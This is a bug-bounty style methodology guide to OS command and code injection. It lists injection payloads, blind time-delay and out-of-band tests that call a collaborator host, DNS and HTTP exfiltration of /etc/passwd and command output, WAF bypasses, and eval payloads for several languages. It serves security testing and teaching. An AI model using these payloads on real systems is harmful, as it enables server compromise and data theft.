# Command Injection & Code Injection

## Overview
Command injection occurs when user-supplied input is incorporated into an OS-level command without proper sanitization, allowing arbitrary command execution. Code injection is the analogous vulnerability at the language runtime level.

---

## Why It Happens
- User input passed to `system()`, `exec()`, `popen()`, `subprocess`, `eval()` without sanitization
- Shell metacharacters (`; | & $() \`\``) not filtered or escaped
- Command template built via string concatenation
- "Safe" wrappers used incorrectly (passing shell=True in Python subprocess)
- Server-side eval of user-supplied expressions (JS, Groovy, Jinja2 in code context)

---

## Testing Mindset
- OS commands are invoked server-side when the app needs to run a system tool: image conversion, file archiving, network diagnostics, PDF generation, DNS lookup, ping, scan, etc.
- Bug: developer writes `ping $userInput` without quoting
- Injection characters: `;`, `|`, `&&`, `||`, `` ` ``, `$()`, `\n`
- Blind injection (no output) is common — use timing (`sleep 5`) or OOB callbacks (DNS via `curl` or `nslookup`)
- Time-based confirmation: if `sleep 5` causes a 5-second delay, injection is confirmed

---

## Where To Test
- Network diagnostic tools (ping, traceroute, nslookup, whois)
- File conversion features (ImageMagick, FFmpeg, Ghostscript)
- Archive creation/extraction
- Email sending with user-controlled parameters
- Log search / grep functionality
- Server-side rendering with user-supplied scripts
- Domain validation endpoints
- Import features that invoke external tools

---

## Testing Methodology

### Step 1 — Identify Potential Injection Points
Parameters that are likely passed to shell commands:
- IP addresses / hostnames (ping, DNS tools)
- Filenames used in processing
- Archive/format types
- Email addresses
- Usernames used in system operations
- Domain names

### Step 2 — Inject Shell Metacharacters
Append to normal input:
```
; id
| id
&& id
|| id
`id`
$(id)
& id
%0a id         (URL-encoded newline)
%0aid
```

Full examples:
```
?host=127.0.0.1;id
?host=127.0.0.1|whoami
?host=127.0.0.1`id`
?host=127.0.0.1$(id)
?filename=test.pdf;id
```

### Step 3 — Blind Injection via Time Delay
When no output is visible:
```
?host=127.0.0.1;sleep+5
?host=127.0.0.1|sleep 5
?host=127.0.0.1$(sleep 5)
?host=127.0.0.1`sleep 5`

# Windows:
?host=127.0.0.1&ping -n 5 127.0.0.1
?host=127.0.0.1|timeout /t 5
```
A 5-second response delay confirms injection.

### Step 4 — Out-of-Band Confirmation
Use Burp Collaborator or interactsh to detect blind command injection via DNS:
```
?host=127.0.0.1;nslookup YOUR_COLLABORATOR_URL
?host=127.0.0.1;curl https://YOUR_COLLABORATOR_URL
?host=127.0.0.1;wget https://YOUR_COLLABORATOR_URL
?host=`nslookup YOUR_COLLABORATOR_URL`
?host=$(curl https://YOUR_COLLABORATOR_URL)
```
An incoming DNS request to Collaborator = confirmed blind command injection.

### Step 5 — Exfiltrate Data via DNS
```bash
# Exfiltrate /etc/passwd first line via DNS
;nslookup $(cat /etc/passwd | head -1 | base64 | tr -d '\n').YOUR_COLLABORATOR
;curl "https://YOUR_COLLABORATOR/$(id | base64)"
;wget "https://YOUR_COLLABORATOR/?x=$(whoami)"
```

### Step 6 — WAF Bypass Techniques
```bash
# Space bypass
{id}
{cat,/etc/passwd}
cat</etc/passwd
IFS=,;cat,/etc/passwd

# Quote bypass
c'a't /etc/passwd
c"a"t /etc/passwd

# Encode with $()
$(printf "\x69\x64")   # prints "id"

# Variable splitting
a=i;b=d;$a$b
```

### Step 7 — Code Injection (Language-Level)
If the app uses `eval()` or similar:

**JavaScript (Node.js):**
```javascript
// If eval() is called on user input
?expr=require('child_process').exec('id')
```

**Python:**
```python
eval("__import__('os').system('id')")
exec("import os; os.system('id')")
```

**PHP:**
```php
?cmd=system('id');
?code=passthru('id');
```

**Groovy (Jenkins/Grails):**
```groovy
"id".execute().text
["bash", "-c", "id"].execute().text
```

---

## Practical Test Cases

- `?host=127.0.0.1;sleep+5` — 5-second delay?
- `?host=127.0.0.1;nslookup+COLLABORATOR_URL` — DNS callback?
- `?domain=test.com|id` — `id` output in response?
- `?filename=test.pdf;curl+https://COLLABORATOR` — HTTP callback?
- `?host=127.0.0.1$(id)` — command substitution?
- `?ip=127.0.0.1%0a id` — newline injection?
- `?host=127.0.0.1;cat /etc/passwd` — file read?
- `?cmd=id` on any endpoint (parameter name directly)
- Filename in upload: `test;id.jpg`
- `?format=pdf;sleep 5`

---

## Burp Suite Testing

- **Collaborator**: generate OOB callback URLs for DNS-based detection
- **Repeater**: test each injection variant manually; observe response time for blind injection
- **Active Scanner**: detects basic OS command injection
- **Intruder**: fuzz with command injection payload list

---

## Automation Ideas

```bash
# commix — automated command injection tool
commix --url="https://target.com/ping?host=INJECT_HERE" --level=3

# Nuclei
nuclei -u https://target.com -t vulnerabilities/injection/command-injection.yaml

# ghauri for SQLi-style injection scanning also covers some injection vectors
```

---

## Common Developer Mistakes

- `subprocess.call("ping " + host, shell=True)` — shell=True with user input = injectable
- PHP `exec("convert " . $_GET['file'] . " output.jpg")` — classic ImageMagick injection point
- Not using parameterized shell commands: `subprocess.run(["ping", host])` (safe) vs `shell=True` (unsafe)
- Insufficient allowlisting: only blocking `;` but not `|`, `&&`, backticks, `$()`
- Trusting "type-safe" inputs: even an IP address can contain injection characters if not validated with a strict regex

---

## Real Bug Bounty Scenarios

- **Ping utility**: `/api/network/ping?host=127.0.0.1;cat /etc/passwd` → app runs `ping 127.0.0.1;cat /etc/passwd` → passwd output in response
- **ImageMagick injection (ImageTragick)**: file upload processed by vulnerable ImageMagick version → crafted filename triggers RCE
- **Blind injection via DNS**: `?domain=test.com|nslookup attacker.com` — Collaborator receives DNS request → confirmed blind injection → exfiltrated AWS credentials via DNS
- **PDF generator**: Wkhtmltopdf called as `exec("wkhtmltopdf " + url + " out.pdf")` → URL contains `|id` → output included in PDF

---

## Chaining Opportunities

- **Command Injection → RCE → Full Server Compromise**
- **Blind Command Injection + SSRF** (OOB via both techniques)
- **File Upload + Command Injection** (via filename or metadata processing)
- **Command Injection → Credential Theft → Lateral Movement**

---

## Reporting Notes

- **Impact**: full RCE — highest possible impact
- **Evidence**: command output in response; or Collaborator DNS interaction log; or time-delay proof
- **PoC**: always use safe commands (`id`, `sleep`, `nslookup`) — never run destructive commands
- **Severity**: P1 always for confirmed command injection
